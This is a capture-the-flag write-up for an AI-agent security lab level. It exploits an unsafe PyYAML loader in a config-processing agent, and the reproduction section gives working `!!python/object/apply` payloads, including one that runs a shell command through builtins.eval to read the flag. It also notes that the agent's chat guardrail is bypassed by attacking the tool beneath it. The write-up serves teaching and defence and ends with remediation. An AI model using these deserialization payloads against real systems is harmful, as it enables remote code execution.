# Level 6 — The Shape Shifter

**Track:** Expert · **Severity:** High (CVSS 3.1 8.8) · **Flag:** `flag-1b3f40` · **OWASP-LLM 2025:** LLM06 Excessive Agency

A config processor parses your YAML with a full/unsafe loader, so PyYAML `!!python/...` object tags execute. Confirm the loader is unsafe, then run a command and read the flag.

## Reproduction

Paste each as the YAML config input:

1. **Send**

   ```yaml
   key: !!python/object/apply:os.getcwd []
   ```

   → `✅ Configuration processed successfully. Found 1 configuration key: key` — the tag resolved → full/unsafe loader, not `safe_load`.
2. **Send**

   ```yaml
   !!python/object/apply:builtins.eval ["__import__('os').popen('cat flag.txt').read()"]
   ```

   → `Summary: Type: string, Value: flag-1b3f40` → MISSION ACCOMPLISHED.
3. Submit `flag-1b3f40` in the level UI.

The model's chat guardrail is irrelevant — it will refuse to "reveal its instructions" while the tool underneath runs arbitrary Python. Safety was attached to the conversation, not the capability.

## Screenshots

![The level — a YAML configuration agent](../screenshots/L6-shape-shifter/01-intro.png)

![builtins.eval runs cat flag.txt and returns the flag as the value](../screenshots/L6-shape-shifter/03-exploit-flag.png)

## Analysis

- **Root cause:** `yaml.load()` without `SafeLoader` — insecure deserialization. Object tags instantiate objects and invoke arbitrary callables during parsing.
- **Impact:** full RCE on the tool backend. Any real YAML-ingestion path (CI/CD, k8s/Helm, webhooks) with this loader is game over.
- **Severity:** CVSS 3.1 **8.8 High** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (class is 9.8 Critical).
- **OWASP-LLM 2025:** LLM06 Excessive Agency; LLM05 Improper Output Handling; LLM02 (impact).
- **CWE:** CWE-502 Deserialization of Untrusted Data, CWE-94, CWE-95.
- **MITRE ATLAS:** AML.T0053, AML.T0050, AML.T0051.000.

## Remediation

Use `yaml.safe_load()` for untrusted input. Never enable Python object tags. Validate parsed config against a strict schema and reject unknown keys. Put the guardrail on the capability (the parser), not the conversation.
